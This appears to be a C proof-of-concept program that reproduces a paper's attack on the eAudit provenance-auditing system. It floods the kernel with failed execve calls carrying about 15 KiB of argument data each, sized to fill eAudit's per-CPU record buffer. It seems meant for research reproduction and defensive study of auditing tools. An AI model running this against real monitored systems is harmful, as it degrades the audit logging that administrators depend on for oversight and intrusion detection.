#define _GNU_SOURCE
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/syscall.h>
#include <unistd.h>

#define ATTACK_ARG_COUNT 128
#define ATTACK_ARG_BYTES 120

int main(int argc, char **argv) {
    if (argc != 2) {
        fprintf(stderr, "Usage: %s <loops>\n", argv[0]);
        return 1;
    }

    char *end = NULL;
    errno = 0;
    long long loops = strtoll(argv[1], &end, 10);
    if (errno != 0 || end == argv[1] || *end != '\0' || loops <= 0) {
        fprintf(stderr, "loops must be a positive integer\n");
        return 1;
    }

    static char arg_storage[ATTACK_ARG_COUNT][ATTACK_ARG_BYTES];
    static char *attack_argv[ATTACK_ARG_COUNT + 1];
    static char *const tiny_envp[] = {NULL};
    const char *bad_path = "/eprov-invalid-execve-target-does-not-exist";

    /*
     * The paper's attack relies on failed execve calls whose audit records are
     * several KiB. A valid user pointer naming a nonexistent file makes the
     * kernel reject the call while allowing eAudit's entry probe to serialize
     * both the pathname and argv. Keep the payload just below eAudit's 16-KiB
     * per-CPU record buffer.
     */
    for (size_t i = 0; i < ATTACK_ARG_COUNT; ++i) {
        int prefix = snprintf(arg_storage[i], ATTACK_ARG_BYTES,
                              "eprov-invalid-execve-%03zu-", i);
        if (prefix < 0 || prefix >= ATTACK_ARG_BYTES) return 1;
        for (size_t j = (size_t)prefix; j + 1 < ATTACK_ARG_BYTES; ++j)
            arg_storage[i][j] = (char)('a' + (i + j) % 26);
        arg_storage[i][ATTACK_ARG_BYTES - 1] = '\0';
        attack_argv[i] = arg_storage[i];
    }
    attack_argv[ATTACK_ARG_COUNT] = NULL;

    for (long long i = 0; i < loops; ++i) {
        (void)syscall(SYS_execve, bad_path, attack_argv, tiny_envp);
    }
    return 0;
}
